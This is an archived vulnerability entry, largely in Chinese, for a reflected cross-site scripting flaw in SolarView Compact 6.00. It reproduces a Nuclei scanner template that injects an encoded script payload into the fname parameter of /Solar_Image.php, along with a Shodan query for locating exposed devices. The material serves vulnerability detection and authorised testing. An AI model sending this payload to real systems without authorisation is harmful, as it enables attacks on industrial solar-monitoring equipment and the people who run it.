---
title: 'solarview-compact-xss: SolarView Compact 6.00 - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: contec
product: SolarView Compact
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/solarview-compact-xss.yaml
biupoc_url: https://poc.biu.life/ti/ONEzQ4fm6dk_BKIhRtBmNqmDUZLU9L4cugcOqTV7dd8lU4yve-hTTND77bflqWyg_XKR_WsOziCFmES6Cbo6-QIS5LyuuP6N88i8BJmJrChye9SW
references:
- https://www.exploit-db.com/exploits/50968
- https://www.exploit-db.com/exploits/50967
- https://nvd.nist.gov/vuln/detail/CVE-2022-29301
- https://nvd.nist.gov/vuln/detail/CVE-2022-31373
- https://nvd.nist.gov/vuln/detail/CVE-2022-29299
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2022/CVE-2022-29301.yaml
- https://www.broadcom.com/support/security-center/attacksignatures/detail?asid=33764
- https://jvn.jp/en/vu/JVNVU93526386/index.html
- https://s4e.io/tools/solarview-compact-6-00-pow-cross-site-scripting-xss-cve-2022-29301
- https://pentest-tools.com/vulnerabilities-exploits/solarview-compact-600-cross-site-scripting_2202
---

# solarview-compact-xss: SolarView Compact 6.00 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ONEzQ4fm6dk_BKIhRtBmNqmDUZLU9L4cugcOqTV7dd8lU4yve-hTTND77bflqWyg_XKR_WsOziCFmES6Cbo6-QIS5LyuuP6N88i8BJmJrChye9SW) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：SolarView Compact
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

SolarView Compact 6.00 contains a cross-site scripting vulnerability via fname at /Solar_Image.php.

## PoC

```yaml
id: solarview-compact-xss

info:
  name: SolarView Compact 6.00 - Cross-Site Scripting
  author: ritikchaddha
  severity: high
  description: |
    SolarView Compact 6.00 contains a cross-site scripting vulnerability via fname at /Solar_Image.php.
  reference:
    - https://www.exploit-db.com/exploits/50968
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-79
    cpe: cpe:2.3:h:contec:solarview_compact:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.html:"SolarView Compact"
    product: solarview_compact
    vendor: contec
  tags: xss,solarview,edb,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/Solar_Image.php?mode=resize&fname=test%22%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E'

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'value="test"><script>alert(document.domain)</script>">'

      - type: word
        part: header
        words:
          - "text/html"

      - type: status
        status:
          - 200
# digest: 4a0a0047304502207a58f08b037d15c8b31c49c8e31c87d037a700ac24d5051d38d7796d994e879b022100913b7a93d909528e55103d1f29b9be3f96e14f9c6dea2eb48f1d30438463d5aa:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_solarview-compact-xss-solarview-compact-6-00-cross-site-scripting.yaml`](../../pocs/2025/2025_solarview-compact-xss-solarview-compact-6-00-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/solarview-compact-xss.yaml
- https://www.exploit-db.com/exploits/50968
- https://www.exploit-db.com/exploits/50967
- https://nvd.nist.gov/vuln/detail/CVE-2022-29301
- https://nvd.nist.gov/vuln/detail/CVE-2022-31373
- https://nvd.nist.gov/vuln/detail/CVE-2022-29299
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2022/CVE-2022-29301.yaml
- https://www.broadcom.com/support/security-center/attacksignatures/detail?asid=33764
- https://jvn.jp/en/vu/JVNVU93526386/index.html
- https://s4e.io/tools/solarview-compact-6-00-pow-cross-site-scripting-xss-cve-2022-29301
- https://pentest-tools.com/vulnerabilities-exploits/solarview-compact-600-cross-site-scripting_2202
